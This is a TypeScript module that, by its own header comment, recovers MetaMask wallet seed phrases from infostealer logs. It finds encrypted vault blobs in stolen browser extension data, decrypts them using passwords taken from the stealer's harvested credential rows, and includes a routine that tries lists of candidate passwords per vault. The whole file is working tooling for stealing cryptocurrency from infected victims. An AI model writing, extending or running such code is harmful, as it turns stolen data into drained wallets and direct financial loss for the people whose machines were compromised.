/**
 * MetaMask vault recovery from stealer artifacts.
 *
 * MetaMask stores an encrypted vault JSON ({ data, iv, salt, keyMetadata }) in
 * the extension's LevelDB (Local Extension Settings). The vault password comes
 * from the stealer's browser-password rows for the MetaMask extension. With
 * both we can decrypt the vault and recover the BIP39 mnemonic.
 *
 *   key        = PBKDF2-HMAC-SHA512(password, salt, iterations=600000, 32 bytes)
 *   plaintext  = AES-256-GCM(key, iv=first 16 bytes of iv field, ct||tag)
 *   mnemonic   = JSON.parse(plaintext).vault.data
 */
import { createDecipheriv, pbkdf2Sync } from "node:crypto";
import { validateMnemonic } from "@scure/bip39";
import { wordlist } from "@scure/bip39/wordlists/english.js";

export type MetaMaskVault = {
  data: string;
  iv: string;
  salt: string;
  iterations: number;
  key: string;
};

const VAULT_RE = /\{"data":"([A-Za-z0-9+/=]{40,})","iv":"([A-Za-z0-9+/=]{16,})","salt":"([A-Za-z0-9+/=]{16,})"[\s\S]{0,800}?"iterations":(\d+)/g;

/** Find vault JSON blobs inside decoded LevelDB/file payload text. */
export function findMetaMaskVaults(text: string): MetaMaskVault[] {
  const out: MetaMaskVault[] = [];
  const seen = new Set<string>();
  let m: RegExpExecArray | null;
  VAULT_RE.lastIndex = 0;
  while ((m = VAULT_RE.exec(text)) !== null) {
    const vault: MetaMaskVault = { data: m[1], iv: m[2], salt: m[3], iterations: Number(m[4]) || 600_000, key: `${m[2]}:${m[3]}` };
    if (seen.has(vault.key)) continue;
    seen.add(vault.key);
    out.push(vault);
  }
  return out;
}

/** Try one password against one vault; returns the BIP39 mnemonic or null. */
export function decryptMetaMaskVault(vault: MetaMaskVault, password: string): string | null {
  try {
    const iterations = Math.min(Math.max(vault.iterations || 600_000, 1000), 2_000_000);
    const salt = Buffer.from(vault.salt, "base64");
    const ivFull = Buffer.from(vault.iv, "base64");
    const iv = ivFull.subarray(0, 16);
    const blob = Buffer.from(vault.data, "base64");
    if (blob.length < 17) return null;
    const ct = blob.subarray(0, blob.length - 16);
    const tag = blob.subarray(blob.length - 16);
    const key = pbkdf2Sync(Buffer.from(password, "utf8"), salt, iterations, 32, "sha512");
    const decipher = createDecipheriv("aes-256-gcm", key, iv);
    decipher.setAuthTag(tag);
    const plain = Buffer.concat([decipher.update(ct), decipher.final()]).toString("utf8");
    const parsed = JSON.parse(plain) as { vault?: { data?: unknown }; data?: unknown };
    const candidate = typeof parsed?.vault?.data === "string" ? parsed.vault.data : typeof parsed?.data === "string" ? parsed.data : "";
    const phrase = candidate.trim().toLowerCase().replace(/\s+/g, " ");
    if (phrase && validateMnemonic(phrase, wordlist)) return phrase;
    return null;
  } catch {
    return null;
  }
}

/** Try a bounded list of passwords against vaults; returns first valid mnemonic per vault. */
export function crackMetaMaskVaults(vaults: MetaMaskVault[], passwords: string[], maxAttempts = 30): Array<{ vault: MetaMaskVault; password: string; mnemonic: string }> {
  const out: Array<{ vault: MetaMaskVault; password: string; mnemonic: string }> = [];
  let attempts = 0;
  const tried = new Set<string>();
  for (const vault of vaults) {
    for (const password of passwords) {
      if (!password || tried.has(`${vault.key}|${password}`)) continue;
      tried.add(`${vault.key}|${password}`);
      if (attempts++ >= maxAttempts) return out;
      const mnemonic = decryptMetaMaskVault(vault, password);
      if (mnemonic) {
        out.push({ vault, password, mnemonic });
        break;
      }
    }
  }
  return out;
}
